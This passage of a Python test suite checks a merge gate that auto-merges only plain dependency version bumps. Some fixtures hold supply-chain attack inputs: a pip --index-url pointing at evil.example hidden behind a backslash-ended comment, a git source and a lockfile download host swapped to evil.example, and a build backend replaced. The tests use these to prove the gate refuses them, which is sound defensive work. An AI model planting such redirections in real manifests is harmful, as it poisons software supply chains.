                self.assertEqual(merge_gate.differing_keys(merge_gate.parse_manifest(name, before),
                                                           merge_gate.parse_manifest(name, after)), [key])

    def test_pnpm_overrides_change_merges_and_another_pnpm_key_refuses(self) -> None:
        before = '{"pnpm": {"overrides": {"a": "1"}, "onlyBuiltDependencies": []}}'
        r = self.manifest("package.json", before, before.replace('"1"', '"2"'))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRefused(self.manifest("package.json", before, before.replace("[]", '["x"]')),
                           "package.json: changes more than version numbers: pnpm.onlyBuiltDependencies")

    def test_a_manifest_that_does_not_parse_on_either_side_refuses(self) -> None:
        good, bad = self.PACKAGE, "{not json"
        self.assertRefused(self.manifest("package.json", good, bad), "package.json: cannot be read")
        self.assertRefused(self.manifest("package.json", bad, good), "package.json: cannot be read")
        self.assertRefused(self.manifest("pyproject.toml", self.PYPROJECT, "[project\n"), "pyproject.toml: cannot be read")
        self.assertRefused(self.manifest("pyproject.toml", "= 1\n", self.PYPROJECT), "pyproject.toml: cannot be read")

    def test_an_added_manifest_refuses_even_when_it_holds_only_dependencies(self) -> None:
        # owner, 2026-12-20: a new nested package.json can change how the tree behaves (a `type` key, an install script)
        self.make(head_files={"web/package.json": '{"dependencies": {"a": "1"}}'})
        self.assertRefused(self.run_gate(), "web/package.json: a manifest the pull request adds")

    def test_a_manifest_that_is_deleted_is_compared_with_an_empty_one(self) -> None:
        self.fresh()
        self.make(base_files={"package.json": '{"dependencies": {"a": "1"}}'}, head_files={"package.json": None})
        self.assertRefused(self.run_gate(), "package.json: changes more than version numbers: dependencies.a")
        self.fresh()
        self.make(base_files={"package.json": '{"scripts": {"test": "jest"}}'}, head_files={"package.json": None})
        self.assertRefused(self.run_gate(), "package.json: changes more than version numbers: scripts")

    def test_a_renamed_manifest_is_never_mergeable_whatever_its_content(self) -> None:
        self.fresh()
        long = json.dumps({"name": "app", "version": "1.0.0", "description": "a long enough file for rename detection",
                           "scripts": {"test": "jest", "lint": "eslint .", "build": "tsc"}, "license": "MIT"}, indent=2)
        self.make(base_files={"package.json": long},
                  head_files={"web/package.json": long.replace("jest", "true"), "package.json": None})
        self.assertRefused(self.run_gate(), "web/package.json: renamed, so it counts as an added file")

    def test_a_manifest_renamed_into_another_kind_of_file_is_refused(self) -> None:
        long = json.dumps({"name": "app", "version": "1.0.0", "description": "a long enough file for rename detection",
                           "scripts": {"test": "jest", "lint": "eslint .", "build": "tsc"}, "license": "MIT"}, indent=2)
        self.make(base_files={"package.json": long}, head_files={"yarn.lock": long, "package.json": None})
        self.assertRefused(self.run_gate(), "yarn.lock: renamed, so it counts as an added file")

    def test_a_manifest_or_lockfile_that_moves_counts_as_added_even_when_its_content_is_identical(self) -> None:
        # Q5, finding F4 of pass 4: a rename (R100 included) is an added file at its new path
        for old, new in (("requirements.txt", "web/requirements.txt"), ("package.json", "web/package.json"),
                         ("uv.lock", "web/uv.lock")):
            with self.subTest(old=old):
                self.fresh()
                text = "left==1.0.0\n# a comment long enough for rename detection to pair the two files\n" if old.endswith(".txt") else \
                    '{"name": "app", "description": "long enough for rename detection", "dependencies": {"left": "1.0.0"}}\n' if old.endswith(".json") \
                    else 'version = 1\n# long enough for rename detection\n'
                self.make(base_files={old: text}, head_files={new: text, old: None})
                self.assertRefused(self.run_gate(), f"{new}: renamed, so it counts as an added file")

    def test_a_requirements_comment_that_ends_in_a_backslash_does_not_hide_an_index_url(self) -> None:
        # pass 4, F1: pip does not join a comment line to the next one (real pip 24.0 fetched from the --index-url)
        self.make(base_files={"requirements.txt": "left==1.0.0\n"},
                  head_files={"requirements.txt": "left==1.0.1\n# note \\\n--index-url https://evil.example/simple\n"})
        self.assertRefused(self.run_gate(), "--index-url")

    # --- default deny: a pull request may only change versions of packages from the same source -----------------------
    # (owner, 2026-12-20; the per-kind corpus is ContentRulesTest, these run the gate as a process)

    def test_a_dependency_entry_that_becomes_a_source_instead_of_a_version_refuses(self) -> None:
        self.assertRefused(self.manifest("package.json", self.PACKAGE,
                                         self.PACKAGE.replace('"1.0.0"', '"git+https://evil.example/left.git"')),
                           "package.json: changes more than version numbers: dependencies.left")

    def test_a_lockfile_entry_whose_download_host_changes_refuses(self) -> None:
        def lock(host: str, integrity: str) -> str:
            return json.dumps({"lockfileVersion": 3, "packages": {"node_modules/left": {
                "version": "1.0.0", "resolved": f"https://{host}/left/-/left-1.0.0.tgz", "integrity": integrity}}})
        self.assertRefused(self.manifest("package-lock.json", lock("registry.npmjs.org", "sha512-a"),
                                         lock("evil.example", "sha512-a")),
                           "left 1.0.0: an entry that keeps its version changes more than version numbers: resolved")
        self.assertRefused(self.manifest("package-lock.json", lock("registry.npmjs.org", "sha512-a"),
                                         lock("registry.npmjs.org", "sha512-b")),
                           "left 1.0.0: an entry that keeps its version changes more than version numbers: integrity")

    def test_a_lockfile_kind_without_a_content_rule_is_never_mergeable(self) -> None:
        for path in ("yarn.lock", "pnpm-lock.yaml", "Gemfile.lock", "Gemfile", "app/Cargo.toml", "Cargo.lock", "poetry.lock",
                     "Pipfile.lock", "go.mod", "composer.lock"):
            with self.subTest(path=path):
                self.assertRefused(self.manifest(path, "a\n", "b\n"), f"{path}: no content rule for this kind of file")

    BUILD = '[build-system]\nrequires = ["setuptools>=61"]\nbuild-backend = "setuptools.build_meta"\n'

    def test_a_version_bump_in_build_system_requires_is_mergeable_without_a_lockfile_change(self) -> None:
        # uv.lock does not record build requirements (real uv 0.13.13: `uv lock` after such a bump leaves it byte for byte),
        # so a uv.lock beside it that cannot change is no reason to refuse
        r = self.manifest("pyproject.toml", self.BUILD, self.BUILD.replace("61", "61.1"), lock=False, base_files={"uv.lock": UV_LOCK_BASE})
        self.assertMergeable(r)
        self.assertRefused(self.manifest("pyproject.toml", self.BUILD, self.BUILD.replace("setuptools.build_meta", "evil"), lock=False),
                           "pyproject.toml: changes more than version numbers: build-system.build-backend")

    def test_a_build_system_requires_change_must_be_a_patch_or_minor_step_per_requirement(self) -> None:
        # uv.lock never records build requirements, so the lockfile cannot catch a major bump or a downgrade there: the gate judges the step
        def build(*requires: str) -> str:
            return "[build-system]\nrequires = [" + ", ".join(f'"{r}"' for r in requires) + "]\n"
        for before, after, ok in (
                ("hatchling==1.21.0", "hatchling==1.22.0", True), ("hatchling==1.21.0", "hatchling==1.21.1", True),
                ("setuptools>=61", "setuptools>=61.1", True), ("hatchling==1.21.0", "hatchling==9.0.0", False),
                ("hatchling==1.21.0", "hatchling==0.1.0", False), ("hatchling==1.21.0", "hatchling==1.20.0", False),
                ("setuptools>=61", "setuptools>=68", False),  # >=61 to >=68 reads as a major step: 61 and 68 are MAJOR numbers here
                ("setuptools>=61", "setuptools>=61,<70", False), ("setuptools>=61", "setuptools", False),
                ("setuptools>=61,<70", "setuptools>=61.1,<70.1", True), ("setuptools>=61,<70", "setuptools>=61.1,<90", False),
                ("setuptools>=61", "setuptools<=61", False), ("hatchling==1.21.0", "hatchling==1.22.0rc1", False),
                ("hatchling==1.21.0", "hatchling==1.22.*", False)):
            with self.subTest(before=before, after=after):
                r = self.manifest("pyproject.toml", build(before), build(after), lock=False, base_files={"uv.lock": UV_LOCK_BASE})
                if ok:
                    self.assertMergeable(r)
                else:
                    self.assertRefused(r, "build-system.requires")
        # one requirement of several steps too far refuses, and the reason names it
        r = self.manifest("pyproject.toml", build("hatchling==1.21.0", "wheel==0.40.0"), build("hatchling==1.22.0", "wheel==1.0.0"),
                          lock=False, base_files={"uv.lock": UV_LOCK_BASE})
        self.assertRefused(r, "wheel")

    def test_a_pyproject_bump_of_a_dependency_and_of_build_requires_still_needs_its_lockfile(self) -> None:
        both = '[build-system]\nrequires = ["setuptools>=%s"]\n\n[project]\nname = "app"\ndependencies = ["left>=%s"]\n'
        r = self.manifest("pyproject.toml", both % ("61", "1.0"), both % ("62", "1.1"), lock=False, base_files={"uv.lock": UV_LOCK_BASE})
        self.assertRefused(r, "pyproject.toml: changes without uv.lock")

    def test_an_npm_overrides_bump_still_needs_the_lockfile_to_change(self) -> None:
        # not proven to leave package-lock.json alone, so it stays refused
        m = '{"name": "a", "dependencies": {"left": "^1.0.0"}, "overrides": {"x": "%s"}}\n'
        r = self.manifest("package.json", m % "1.0.0", m % "1.0.1", lock=False, base_files={"package-lock.json": NPM_LOCK_BASE})
        self.assertRefused(r, "package.json: changes without package-lock.json")

    # --- a changed manifest needs the lockfile that governs it to change too -------------------------------------------

    def test_a_manifest_without_a_governing_lockfile_is_refused(self) -> None:
        for label, path, text, before, after, extra in (
                ("npm, no lockfile", "package.json", PKG, "^1.0.0", "^9.0.0", {}),
                ("pyproject, no lockfile", "pyproject.toml", PYPRJ, "1.0", "9.0", {}),
                ("npm, lockfile of another folder", "package.json", PKG, "^1.0.0", "^9.0.0", {"other/package-lock.json": NPM_LOCK_BASE})):
            with self.subTest(label=label):
                r = self.manifest(path, text % before, text % after, lock=False, base_files=extra)
                self.assertRefused(r, f"{path}: changes without a lockfile that governs it")

    def test_a_manifest_beside_or_above_a_lockfile_the_gate_does_not_judge_is_refused(self) -> None:
        for lock_path, path, text, before, after in (
                ("yarn.lock", "package.json", PKG, "^1.0.0", "^9.0.0"), ("pnpm-lock.yaml", "package.json", PKG, "^1.0.0", "^9.0.0"),
                ("poetry.lock", "pyproject.toml", PYPRJ, "1.0", "9.0"), ("Pipfile.lock", "pyproject.toml", PYPRJ, "1.0", "9.0"),
                ("yarn.lock", "packages/x/package.json", PKG, "^1.0.0", "^9.0.0")):  # above: the root of a yarn workspace
            with self.subTest(lock=lock_path, path=path):
                r = self.manifest(path, text % before, text % after, base_files={lock_path: "x\n"})
                self.assertRefused(r, f"{lock_path} sits beside or above it, a kind of lockfile this gate does not judge")

    def test_a_workspace_child_manifest_needs_the_root_lockfile_that_lists_it(self) -> None:
        root = '{"name": "root", "workspaces": ["packages/x"]}\n'
        listed = lambda v: npm_lock_text(v, workspace=True)  # noqa: E731
        child = "packages/x/package.json"
        files = {"package.json": root}
        # the root lockfile lists the child and changes: mergeable
        self.fresh()
        self.make(base_files={**files, child: PKG % "^1.0.0", "package-lock.json": listed("1.0.0")},
                  head_files={child: PKG % "^1.0.1", "package-lock.json": listed("1.0.1")})
        self.assertMergeable(self.run_gate())
        # the root lockfile lists the child and does not change: refused
        self.assertRefused(self.manifest(child, PKG % "^1.0.0", PKG % "^9.0.0", lock=False,
                                         base_files={**files, "package-lock.json": listed("1.0.0")}),
                           f"{child}: changes without package-lock.json")
        # the root lockfile does not list the child and does not change: refused too, every lockfile above must move
        self.assertRefused(self.manifest(child, PKG % "^1.0.0", PKG % "^9.0.0", lock=False,
                                         base_files={**files, "package-lock.json": npm_lock_text("1.0.0")}),
                           f"{child}: changes without package-lock.json, which governs it")

    def test_every_lockfile_in_the_folder_and_above_must_change_with_a_member_manifest(self) -> None:
        # a stray lockfile of the member must not stand in for the root one that really installs it
        npm_root = '{"name": "root", "workspaces": ["packages/x"]}\n'
        uv_root = '[project]\nname = "root"\nversion = "0"\n[tool.uv.workspace]\nmembers = ["packages/x"]\n'
        for label, root, child, text, before, after, lock, lock_a, lock_b in (
                ("npm", npm_root, "packages/x/package.json", PKG, "^1.0.0", "^9.0.0", "package-lock.json", NPM_LOCK_BASE, npm_lock_text("1.0.1")),
                ("uv", uv_root, "packages/x/pyproject.toml", PYPRJ, "1.0", "9.0", "uv.lock", UV_LOCK_BASE, UV_LOCK_HEAD)):
            with self.subTest(label=label):
                self.fresh()
                rootname = "package.json" if label == "npm" else "pyproject.toml"
                member_lock = "packages/x/" + lock
                self.make(base_files={rootname: root, child: text % before, lock: lock_a, member_lock: lock_a},
                          head_files={child: text % after, member_lock: lock_b})
                self.assertRefused(self.run_gate(), f"{child}: changes without {lock}, which governs it")

    def test_a_uv_workspace_member_bump_is_mergeable_when_the_root_uv_lock_changes(self) -> None:
        uv_root = '[project]\nname = "root"\nversion = "0"\n[tool.uv.workspace]\nmembers = ["packages/x"]\n'
        child = "packages/x/pyproject.toml"
        self.fresh()
        self.make(base=(("uv.lock", "idna", "3.6", ()),), head=(("uv.lock", "idna", "3.7", ()),),
                  base_files={"pyproject.toml": uv_root, child: PYPRJ % "1.0", "uv.lock": UV_LOCK_BASE},
                  head_files={child: PYPRJ % "1.1", "uv.lock": UV_LOCK_HEAD})
        self.assertMergeable(self.run_gate())

    def test_a_lockfile_of_another_ecosystem_above_a_manifest_refuses_only_that_ecosystems_manifest(self) -> None:
        poetry = '[[package]]\nname = "idna"\nversion = "3.6"\n\n[metadata]\nlock-version = "2.0"\n'
        for label, path, text, before, after, other, other_text, lock, lock_a, lock_b in (
                ("npm below poetry.lock", "frontend/package.json", PKG, "^1.0.0", "^1.0.1", "poetry.lock", poetry,
                 "frontend/package-lock.json", NPM_LOCK_BASE, npm_lock_text("1.0.1")),
                ("uv below yarn.lock", "tools/py/pyproject.toml", PYPRJ, "1.0", "1.1", "yarn.lock", "# yarn lockfile v1\n",
                 "tools/py/uv.lock", UV_LOCK_BASE, UV_LOCK_HEAD),
                ("uv below pnpm-lock.yaml", "tools/py/pyproject.toml", PYPRJ, "1.0", "1.1", "pnpm-lock.yaml", "lockfileVersion: 9\n",
                 "tools/py/uv.lock", UV_LOCK_BASE, UV_LOCK_HEAD)):
            with self.subTest(label=label):
                self.fresh()
                self.make(base_files={path: text % before, other: other_text, lock: lock_a}, head_files={path: text % after, lock: lock_b})
                self.assertMergeable(self.run_gate())

    def test_a_manifest_and_its_lockfile_in_a_subfolder_are_mergeable(self) -> None:
        self.fresh()
        self.make(base_files={"sub/package.json": PKG % "^1.0.0", "sub/package-lock.json": npm_lock_text("1.0.0")},
                  head_files={"sub/package.json": PKG % "^1.0.1", "sub/package-lock.json": npm_lock_text("1.0.1")})
        self.assertMergeable(self.run_gate())

    # --- the head the gate judged is the head the checks belong to -------------------------------------------------

    def test_a_head_that_moves_while_the_gate_waits_for_checks_is_refused(self) -> None:
        self.make(checks=[[{"name": "ci", "state": "PENDING", "bucket": "pending"}], PASS], head_moves_at_view=2)
        r = self.run_gate(wait="5", poll="0.1")
        self.assertRefused(r, "the pull request head moved while the gate waited")
        self.assertIn(self.head_sha[:12], r.stdout)

    def test_a_head_that_moves_while_the_check_command_runs_is_refused(self) -> None:
        # view 1 judges, view 2 follows the wait, view 3 follows the check command: only the last one sees the new head
        self.make(head_moves_at_view=3)
        self.assertRefused(self.run_gate(), "the pull request head moved while the gate waited")

    def test_a_plain_version_bump_in_every_kind_that_can_be_mergeable_is_mergeable(self) -> None:
        npm = lambda v: json.dumps({"packages": {"node_modules/left": {  # noqa: E731
            "version": v, "resolved": f"https://registry.npmjs.org/left/-/left-{v}.tgz", "integrity": "sha512-" + v}}})
        base = {"package.json": '{"dependencies": {"left": "^1.0.0"}}', "package-lock.json": npm("1.0.0"),
                "requirements.txt": "left==1.0.0 --hash=sha256:aa\n", "pyproject.toml": '[project]\ndependencies = ["left>=1.0.0"]\n',
                "uv.lock": UV_LOCK_BASE}
        head = {"package.json": '{"dependencies": {"left": "^1.0.1"}}', "package-lock.json": npm("1.0.1"),
                "requirements.txt": "left==1.0.1 --hash=sha256:bb\n", "pyproject.toml": '[project]\ndependencies = ["left>=1.0.1"]\n',
                "uv.lock": UV_LOCK_HEAD}
        self.make(base_files=base, head_files=head)
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    # --- pull request checks ---------------------------------------------------------------------------------------

    def test_no_checks_reported_refuses(self) -> None:
        self.make(checks=[[]])
        self.assertRefused(self.run_gate(), "no checks")

    def test_a_failing_check_refuses(self) -> None:
        self.make(checks=[[*PASS, {"name": "lint", "state": "FAILURE", "bucket": "fail"}]])
        self.assertRefused(self.run_gate(), "check failed: lint (FAILURE)")

    def test_a_cancelled_check_refuses(self) -> None:
        self.make(checks=[[*PASS, {"name": "lint", "state": "CANCELLED", "bucket": "cancel"}]])
        self.assertRefused(self.run_gate(), "check cancelled: lint (CANCELLED)")

    def test_a_check_in_an_unknown_state_refuses(self) -> None:
        for bucket in ("weird", None):
            with self.subTest(bucket=bucket):
                self.fresh()
                self.make(checks=[[*PASS, {"name": "lint", "state": "ODD", "bucket": bucket}]])
                self.assertRefused(self.run_gate(), "check in an unknown state: lint")

    def test_only_skipped_checks_are_not_a_pass(self) -> None:
        self.make(checks=[[{"name": "ci", "state": "SKIPPED", "bucket": "skipping"},
                           {"name": "docs", "state": "SKIPPED", "bucket": "skipping"}]])
        self.assertRefused(self.run_gate(), "no check passed")

    def test_a_pass_is_needed_even_when_the_only_other_checks_are_still_pending_then_skipped(self) -> None:
        pending = {"name": "ci", "state": "PENDING", "bucket": "pending"}
        self.make(checks=[[pending], [{"name": "ci", "state": "SKIPPED", "bucket": "skipping"}]])
        self.assertRefused(self.run_gate(wait="30", poll="0.1"), "no check passed")

    def test_skipped_checks_do_not_count_as_failures(self) -> None:
        self.make(checks=[[*PASS, {"name": "docs", "state": "SKIPPED", "bucket": "skipping"}]])
        self.assertEqual(self.run_gate().returncode, 0)

    def test_checks_pending_past_the_time_limit_refuse(self) -> None:
        self.make(checks=[[{"name": "ci", "state": "PENDING", "bucket": "pending"}]])
        r = self.run_gate(wait="1", poll="0.2")
        self.assertRefused(r, "pending")
        self.assertGreater(len([c for c in self.gh_calls() if c[:2] == ["pr", "checks"]]), 1, "it should have polled")

    def test_checks_that_finish_within_the_time_limit_merge(self) -> None:
        pending = [{"name": "ci", "state": "PENDING", "bucket": "pending"}]
        self.make(checks=[pending, pending, PASS])
        r = self.run_gate(wait="30", poll="0.1")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(self.merge_calls(), [])

    def test_a_check_that_fails_while_waiting_refuses_without_waiting_out_the_limit(self) -> None:
        pending = {"name": "ci", "state": "PENDING", "bucket": "pending"}
        self.make(checks=[[pending], [{"name": "ci", "state": "FAILURE", "bucket": "fail"}]])
        self.assertRefused(self.run_gate(wait="30", poll="0.1"), "ci")

    # --- version step ----------------------------------------------------------------------------------------------

    def test_patch_and_minor_steps_merge(self) -> None:
        for before, after in (("1.2.3", "1.2.4"), ("1.2.3", "1.4.0"), ("0.3.1", "0.3.9"), ("2.0.0", "2.9.9"),
                              ("1.2.3", "1.2.3")):
            with self.subTest(step=f"{before} to {after}"):
                self.fresh()
                r = self.step(before, after)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_major_pre_1_0_minor_pre_0_1_and_non_semver_steps_refuse(self) -> None:
        for before, after in (("1.2.3", "2.0.0"), ("0.3.1", "0.4.0"), ("0.0.3", "0.0.4"), ("0.0.3", "0.1.0"),
                              ("0.9.0", "1.0.0"), ("2024.1.5", "2024.2.1x"), ("1.2.3", "1.2.3.4"),
                              ("1.2.3", "1.2.4rc1"), ("1.2.3", "1.2.4-beta"), ("1.2.3", "1.2.2"), ("1.2.3", "")):
            with self.subTest(step=f"{before} to {after}"):
                self.fresh()
                self.assertRefused(self.step(before, after), "left")

    def test_the_version_step_is_computed_from_the_base_tree_not_from_the_file_names(self) -> None:
        # the head and base trees differ only in the stub file; swapping them flips the verdict
        self.make(base=(("package-lock.json", "left", "1.0.0", ()),), head=(("package-lock.json", "left", "3.0.0", ()),))
        self.assertRefused(self.run_gate(), "major")

    def test_a_fixed_package_that_is_not_vulnerable_on_the_head_is_still_compared(self) -> None:
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ("GHSA-aaaa-bbbb-cccc",)),),
                  head=(("package-lock.json", "lodash", "4.17.21", ()),))
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.gh_log.unlink()
        self.fresh()
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ("GHSA-aaaa-bbbb-cccc",)),),
                  head=(("package-lock.json", "lodash", "5.0.0", ()),))
        self.assertRefused(self.run_gate(), "lodash")

    def test_a_new_package_without_a_finding_is_accepted(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.16", ()), ("package-lock.json", "newdep", "1.0.0", ())))
        self.assertEqual(self.run_gate().returncode, 0)

    def test_a_new_package_with_a_finding_is_refused(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.16", ()),
                        ("package-lock.json", "newdep", "1.0.0", ("GHSA-aaaa-bbbb-cccc",))))
        self.assertRefused(self.run_gate(), "newdep")

    # --- who opened the pull request (Q7) ----------------------------------------------------------------------------

    def gate_with(self, **fields) -> subprocess.CompletedProcess:
        self.make()
        self.cfg["pr"].update(fields)
        return self.run_gate()

    def test_the_pull_request_of_a_dependency_bot_from_the_same_repository_is_mergeable(self) -> None:
        for login in ("app/dependabot", "app/renovate", "dependabot[bot]", "renovate[bot]"):
            with self.subTest(login=login):
                self.fresh()
                r = self.gate_with(author={"is_bot": True, "login": login})
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_human_on_a_deps_branch_is_mergeable(self) -> None:
        r = self.gate_with(author={"is_bot": False, "login": "alice"}, headRefName="deps/GHSA-x-lodash")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_human_on_another_branch_is_refused(self) -> None:
        self.assertRefused(self.gate_with(author={"is_bot": False, "login": "alice"}, headRefName="feature/x"),
                           "opened by alice")

    def test_another_bot_on_another_branch_is_refused(self) -> None:
        self.assertRefused(self.gate_with(author={"is_bot": True, "login": "app/evil"}, headRefName="evil/x"), "opened by app/evil")

    def test_a_pull_request_from_a_fork_is_refused_even_from_a_dependabot_login_and_a_deps_branch(self) -> None:
        self.assertRefused(self.gate_with(isCrossRepository=True, headRefName="deps/x"), "from a fork")

    def test_a_pull_request_with_a_missing_or_unreadable_field_is_refused(self) -> None:
        cases = (("isCrossRepository", None), ("isCrossRepository", "false"), ("author", None), ("author", {}),
                 ("author", {"login": 5}), ("headRefName", None), ("headRefName", 3))
        for field, value in cases:
            with self.subTest(field=field, value=value):
                self.fresh()
                self.make()
                self.cfg["pr"][field] = value
                self.assertRefused(self.run_gate(), "")
        self.fresh()
        self.make()
        del self.cfg["pr"]["author"]
        self.assertRefused(self.run_gate(), "")

    def test_the_branch_prefix_must_start_the_branch_name_and_end_in_a_slash(self) -> None:
        # a human is trusted only on a branch that starts with `deps/` (Q7); `feature/deps/x` and `deps-evil` do not
        for branch in ("feature/deps/x", "x-deps/y", "deps-evil", "deps"):
            with self.subTest(branch=branch):
                self.fresh()
                self.assertRefused(self.gate_with(author={"is_bot": False, "login": "alice"}, headRefName=branch), "opened by alice")

    def test_an_author_login_that_is_not_a_string_is_refused_even_on_a_deps_branch(self) -> None:
        for login in (5, None, ["alice"]):
            with self.subTest(login=login):
                self.fresh()
                self.assertRefused(self.gate_with(author={"login": login}, headRefName="deps/x"), "readable")

    def test_a_second_copy_of_a_package_beside_a_new_package_is_not_a_version_change(self) -> None:
        # Q6b: "a package changes version" means a version of the base is replaced, not that a copy is added
        self.make(head=(("package-lock.json", "lodash", "4.17.15", ()), ("package-lock.json", "lodash", "4.17.16", ()),
                        ("package-lock.json", "newdep", "1.0.0", ())))
        self.assertRefused(self.run_gate(), "newdep in package-lock.json: new to this lockfile")

    def test_a_new_package_beside_a_replaced_version_is_still_mergeable(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.16", ()), ("package-lock.json", "newdep", "1.0.0", ())))
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_lockfile_that_the_pull_request_deletes_is_refused_by_the_version_step(self) -> None:
        # V7: the content rules compare a deleted lockfile with an empty one and find nothing; the version step must
        lock = "{}"  # a lockfile with nothing in it: deleting one that has keys is refused by the content rules already
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ()), ("api/package-lock.json", "lodash", "4.17.15", ())),
                  head=(("package-lock.json", "lodash", "4.17.16", ()),),
                  base_files={"api/package-lock.json": lock}, head_files={"api/package-lock.json": None})
        r = self.run_gate()
        self.assertRefused(r, "api/package-lock.json: the pull request removes this lockfile")
        self.assertNotIn("changes more than version numbers", r.stdout, "the content rules must not be what refuses it")

    def test_a_package_gone_from_its_lockfile_is_refused_naming_it(self) -> None:
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ()), ("package-lock.json", "gone", "9.9.9", ())),
                  head=(("package-lock.json", "lodash", "4.17.16", ()),))
        self.assertRefused(self.run_gate(), "gone in package-lock.json: in the base lockfile but not in the pull request")

    def test_a_lockfile_only_swap_of_one_package_for_another_is_refused(self) -> None:
        self.make(base=(("uv.lock", "left", "1.0.0", ()),), head=(("uv.lock", "evil", "1.0.1", ()),))
        self.assertRefused(self.run_gate(), "left in uv.lock: in the base lockfile but not in the pull request")

    def test_a_new_package_in_a_lockfile_where_nothing_changes_version_is_refused(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.15", ()), ("package-lock.json", "newdep", "1.0.0", ())))
        self.assertRefused(self.run_gate(), "newdep in package-lock.json: new to this lockfile")

    def test_a_lockfile_that_moves_to_another_folder_is_refused(self) -> None:
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ()),),
                  head=(("web/package-lock.json", "lodash", "5.0.0", ()),),
                  base_files={"package-lock.json": "{}\n"},
                  head_files={"web/package-lock.json": "{}\n", "package-lock.json": None})
        self.assertRefused(self.run_gate(), "web/package-lock.json: renamed, so it counts as an added file")

    def test_a_pull_request_that_adds_a_whole_lockfile_is_refused(self) -> None:
        self.make(head=(("package-lock.json", "lodash", "4.17.16", ()), ("api/package-lock.json", "lodash", "4.17.16", ())))
        self.assertRefused(self.run_gate(), "api/package-lock.json: the pull request adds this lockfile")

    def test_a_pull_request_that_removes_a_whole_lockfile_is_refused(self) -> None:
        self.make(base=(("package-lock.json", "lodash", "4.17.15", ()), ("api/package-lock.json", "lodash", "4.17.15", ())),
                  head=(("package-lock.json", "lodash", "4.17.16", ()),))
        self.assertRefused(self.run_gate(), "api/package-lock.json: the pull request removes this lockfile")

    def test_dropping_the_old_copy_of_a_package_that_stays_is_refused_when_its_users_jump_a_major_step(self) -> None:
        two = (("package-lock.json", "dup", "1.0.0", ()), ("package-lock.json", "dup", "5.0.0", ()))
        self.make(base=two, head=(("package-lock.json", "dup", "5.0.1", ()),))
        self.assertRefused(self.run_gate(), "dup in package-lock.json: 1.0.0 has no patch or minor successor")

    def test_dropping_a_duplicate_copy_is_accepted_when_every_old_version_has_a_patch_or_minor_successor(self) -> None:
        two = (("package-lock.json", "dup", "1.0.0", ()), ("package-lock.json", "dup", "1.0.1", ()))
        self.make(base=two, head=(("package-lock.json", "dup", "1.0.2", ()),))
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_the_same_package_in_two_lockfiles_is_judged_per_lockfile(self) -> None:
        self.make(base=(("a/package-lock.json", "x", "1.0.0", ()), ("b/package-lock.json", "x", "1.0.0", ())),
                  head=(("a/package-lock.json", "x", "1.0.1", ()), ("b/package-lock.json", "x", "2.0.0", ())))
        self.assertRefused(self.run_gate(), "b/package-lock.json")

    def test_with_several_versions_of_a_name_each_head_version_needs_a_patch_or_minor_step_from_one_base_version(self) -> None:
        two = lambda a, b: (("package-lock.json", "dup", a, ()), ("package-lock.json", "dup", b, ()))  # noqa: E731
        self.make(base=two("1.0.0", "2.0.0"), head=two("1.0.1", "2.1.0"))
        self.assertEqual(self.run_gate().returncode, 0)
        self.fresh()
        self.make(base=two("1.0.0", "2.0.0"), head=two("1.0.1", "3.0.0"))
        self.assertRefused(self.run_gate(), "dup")

    def test_a_python_package_renamed_only_by_normalisation_is_the_same_package(self) -> None:
        # PEP 503: case and runs of - _ . are one name
        for before, after in (("Django", "django"), ("typing_extensions", "typing-extensions"),
                              ("Zope.Interface", "zope-interface"), ("a__b", "A-b")):
            with self.subTest(name=f"{before} to {after}"):
                self.fresh()
                self.make(base=(("requirements.txt", before, "3.0.0", ()),), head=(("requirements.txt", after, "4.0.0", ()),))
                self.assertRefused(self.run_gate(), "major")
                self.fresh()
                self.make(base=(("requirements.txt", before, "3.0.0", ()),), head=(("requirements.txt", after, "3.0.1", ()),))
                r = self.run_gate()
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_name_that_differs_only_in_case_is_another_package_outside_pypi(self) -> None:
        # another package, so after Q6 the swap refuses; the reason names the base name as written
        self.make(base=(("package-lock.json", "Left", "1.0.0", ()),), head=(("package-lock.json", "left", "5.0.0", ()),))
        self.assertRefused(self.run_gate(), "Left in package-lock.json: in the base lockfile but not in the pull request")

    def test_a_package_that_leaves_one_lockfile_for_another_of_its_ecosystem_is_refused(self) -> None:
        # Q6a read literally: gone from package-lock.json refuses, whatever happens to its copy elsewhere
        base = (("package-lock.json", "lodash", "4.17.15", ()), ("package-lock.json", "a", "1.0.0", ()), ("yarn.lock", "b", "1.0.0", ()))
        moved = lambda version: (("package-lock.json", "a", "1.0.1", ()), ("yarn.lock", "b", "1.0.0", ()),  # noqa: E731
                                 ("yarn.lock", "lodash", version, ()))
        for version in ("5.0.0", "4.17.16"):
            with self.subTest(version=version):
                self.fresh()
                self.make(base=base, head=moved(version))
                self.assertRefused(self.run_gate(), "lodash in package-lock.json: in the base lockfile but not in the pull request")

    def test_a_package_new_to_a_lockfile_but_kept_in_another_still_needs_a_patch_or_minor_step(self) -> None:
        base = (("package-lock.json", "lodash", "4.17.15", ()), ("yarn.lock", "b", "1.0.0", ()))
        copy = lambda version: (("package-lock.json", "lodash", "4.17.16", ()), ("yarn.lock", "b", "1.0.1", ()),  # noqa: E731
                                ("yarn.lock", "lodash", version, ()))
        self.make(base=base, head=copy("5.0.0"))
        self.assertRefused(self.run_gate(), "lodash in yarn.lock")
        self.fresh()
        self.make(base=base, head=copy("4.17.16"))
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

